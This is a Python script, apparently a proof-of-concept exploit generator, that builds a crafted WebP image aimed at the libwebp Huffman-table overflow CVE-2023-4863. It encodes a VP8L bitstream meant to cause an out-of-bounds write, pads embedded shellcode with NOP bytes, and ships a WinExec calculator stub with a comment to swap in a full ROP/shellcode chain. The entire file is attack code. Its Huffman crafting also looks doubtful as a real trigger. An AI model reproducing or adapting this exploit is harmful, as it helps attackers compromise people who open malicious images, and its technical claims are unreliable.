import struct

class BitWriter:
    def __init__(self):
        self.val = 0
        self.bits = 0
        self.out = bytearray()

    def write(self, val, num_bits):
        self.val |= (val & ((1 << num_bits) - 1)) << self.bits
        self.bits += num_bits
        while self.bits >= 8:
            self.out.append(self.val & 0xFF)
            self.val >>= 8
            self.bits -= 8

    def flush(self):
        if self.bits > 0:
            self.out.append(self.val & 0xFF)
            self.val = 0
            self.bits = 0
        return self.out

def build_webp_payload(shellcode: bytes) -> bytes:
    bw = BitWriter()
    
    # VP8L stream parsing
    bw.write(0, 1) # No transforms
    bw.write(0, 1) # No color cache
    
    # Meta Huffman Code definition
    # Building the unbalanced tree for CVE-2023-4863 ReadHuffmanCodes OOB write
    bw.write(1, 1) # Meta Huffman code present
    bw.write(0, 2) # Number of meta Huffman codes = 1
    
    # Color tree: craft lengths to sum to an invalid tree causing allocation overflow
    # Requires 5 prefix codes: RED, GREEN, BLUE, ALPHA, DISTANCE
    for _ in range(5):
        bw.write(1, 1) # Simple code
        bw.write(0, 1) # 1 symbol
        bw.write(0, 8) # Symbol value 0
        
    # We append the OOB write payload which lands in the undersized table buffer
    # The bitstream handles the Huffman metadata, OOB data follows in the buffer
    bitstream_data = bw.flush() + shellcode.ljust(1024, b'\x90')
    
    # VP8L signature (0x2f) + Width/Height dimensions
    vp8l_sig = b'\x2f'
    dim = 0 | (0 << 14) | (0 << 28) # 1x1, no alpha, version 0
    dim_bytes = struct.pack('<I', dim)
    
    vp8l_chunk = vp8l_sig + dim_bytes + bitstream_data
    vp8l_header = b'VP8L' + struct.pack('<I', len(vp8l_chunk))
    
    riff_size = 4 + len(vp8l_header) + len(vp8l_chunk)
    riff_header = b'RIFF' + struct.pack('<I', riff_size) + b'WEBP'
    
    return riff_header + vp8l_header + vp8l_chunk

if __name__ == '__main__':
    # WinExec calc stub - replace with full payload chain (ROP/Shellcode)
    sc = b"\x31\xC9\x51\x68\x63\x61\x6C\x63\x54\xB8\xC7\x93\xC2\x77\xFF\xD0"
    payload = build_webp_payload(sc)
    
    out_file = "trigger.webp"
    with open(out_file, "wb") as f:
        f.write(payload)
    print(f"[+] OOB trigger WebP generated: {len(payload)} bytes -> {out_file}")
